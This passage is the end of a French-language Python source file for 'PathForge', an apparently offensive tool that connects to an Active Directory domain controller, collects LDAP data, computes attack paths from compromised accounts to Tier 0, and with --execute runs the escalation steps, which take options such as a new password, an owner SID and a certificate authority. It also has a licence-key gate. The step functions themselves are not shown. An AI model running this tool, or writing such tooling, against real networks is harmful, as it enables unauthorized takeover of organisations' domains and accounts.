        for s in chain:
            if s.kind in REMEDIATION and s.kind not in seen:
                seen.append(s.kind)
                parts.append("<p style='font-size:12px;color:#9aa3b2'><span class='tag'>%s</span> %s</p>"
                             % (html.escape(s.kind), html.escape(REMEDIATION[s.kind])))
        parts.append("</div>")

    parts.append("<h2>Journal complet</h2><table><tr><th>horodatage</th><th>étape</th>"
                 "<th>relation</th><th>état</th></tr>")
    for row in store.db.execute("SELECT ts,step,kind,status FROM evidence ORDER BY ts"):
        parts.append("<tr><td>%s</td><td>%s</td><td>%s</td><td>%s</td></tr>"
                     % tuple(html.escape(str(c)) for c in row))
    parts.append("</table>")

    if not lic.pro:
        parts.append("<p style='margin-top:32px;color:#7c8494;font-size:12px'>"
                     "Édition communautaire : exécution limitée à 6 relations. "
                     "Clé pro : python pathforge.py --make-key TON_NOM</p>")

    doc = "\n".join(parts)
    with open(out, "w", encoding="utf-8") as fh:
        fh.write(doc)
    return out


# ---------------------------------------------------------------------------
# CLI
# ---------------------------------------------------------------------------

def die(msg: str) -> None:
    print("[x] " + msg)
    sys.exit(1)


def banner() -> None:
    print("PathForge %s - chemins d'attaque AD" % VERSION)


def main(argv: list[str] | None = None) -> int:
    p = argparse.ArgumentParser(description="PathForge - exploitation de chemins d'attaque Active Directory")
    p.add_argument("--dc")
    p.add_argument("--domain")
    p.add_argument("--user")
    p.add_argument("--password")
    p.add_argument("--ldaps", action="store_true")
    p.add_argument("--owned", action="append", default=[], help="compte déjà compromis (répétable)")
    p.add_argument("--sessions", action="store_true", help="énumération des sessions SMB")
    p.add_argument("--demo", action="store_true", help="lab embarqué, aucune connexion")
    p.add_argument("--db", default="graph.db")
    p.add_argument("--out", default="reports")
    p.add_argument("--limit", type=int, default=10)
    p.add_argument("--execute", action="store_true", help="exécuter les étapes")
    p.add_argument("--only-best", type=int, default=0, help="n'exécuter que les N meilleurs chemins")
    p.add_argument("--paths-only", action="store_true")
    p.add_argument("--new-password")
    p.add_argument("--owner-sid")
    p.add_argument("--ca")
    p.add_argument("--key", help="clé de licence")
    p.add_argument("--make-key", metavar="NOM")
    p.add_argument("--version", action="version", version=VERSION)
    args = p.parse_args(argv)

    if args.make_key:
        print(make_key(args.make_key))
        return 0

    banner()

    lic = License()
    if args.key:
        holder = check_key(args.key)
        if holder:
            lic, lic.holder, lic.pro = License(), holder, True
            print("[+] licence valide : %s" % holder)
        else:
            print("[!] clé invalide, mode communautaire")

    if os.path.exists(args.db) and args.paths_only:
        store = Store(args.db)
    else:
        if os.path.exists(args.db):
            os.remove(args.db)
        store = Store(args.db)

    conn = None
    if args.demo:
        print("[*] mode démo : lab embarqué")
        build_demo(store)
    elif args.paths_only:
        pass
    else:
        for required in ("dc", "domain", "user", "password"):
            if not getattr(args, required):
                die("--%s requis" % required)
        args.domain = args.domain.upper()
        print("[*] connexion à %s" % args.dc)
        conn = ldap_connect(args)
        print("[*] collecte LDAP")
        collect(conn, store, args, lic)

    if store.count() > lic.max_nodes:
        print("[!] %d objets, limite %d en édition communautaire" % (store.count(), lic.max_nodes))

    owned = set()
    for name in args.owned:
        node = store.by_label(name)
        if node:
            owned.add(node.oid)
        else:
            print("[!] point de départ inconnu : %s" % name)
    if not owned:
        candidates = [n for n in store.nodes() if n.kind == "user"]
        if candidates:
            owned.add(candidates[0].oid)
            print("[*] point de départ par défaut : %s" % candidates[0].label)

    print("[*] calcul des chemins")
    chains = find_paths(store, owned, lic, args.limit)
    if not chains:
        print("[!] aucun chemin vers Tier 0")
        return 1

    all_paths = []
    for idx, chain in enumerate(chains, 1):
        steps = stepify(store, chain)
        score = sum(s.weight for s in steps)
        print("\n  chemin %d (score %d)" % (idx, score))
        for s in steps:
            print("   %d. %s -[%s]-> %s" % (s.index, s.src_label, s.kind, s.dst_label))
        if args.execute and (not args.only_best or idx <= args.only_best):
            for step, (src_oid, dst_oid, _k) in zip(steps, chain):
                if not lic.permits(step.kind):
                    step.status = "verrouillé"
                    step.detail = "réservé à l'édition pro"
                    continue
                src, dst = store.node(src_oid), store.node(dst_oid)
                exec_step(conn, store, step, src, dst, args)
        all_paths.append(steps)

    os.makedirs(args.out, exist_ok=True)
    path = os.path.join(args.out, "pathforge-%s.html" % time.strftime("%Y%m%d-%H%M%S"))
    render_report(store, all_paths, args, lic, path)
    print("\n[+] rapport : %s" % os.path.abspath(path))
    if not args.execute:
        print("[i] relance avec --execute pour dérouler les étapes")
    return 0


if __name__ == "__main__":
    try:
        sys.exit(main())
    except KeyboardInterrupt:
        print("\n[!] interrompu")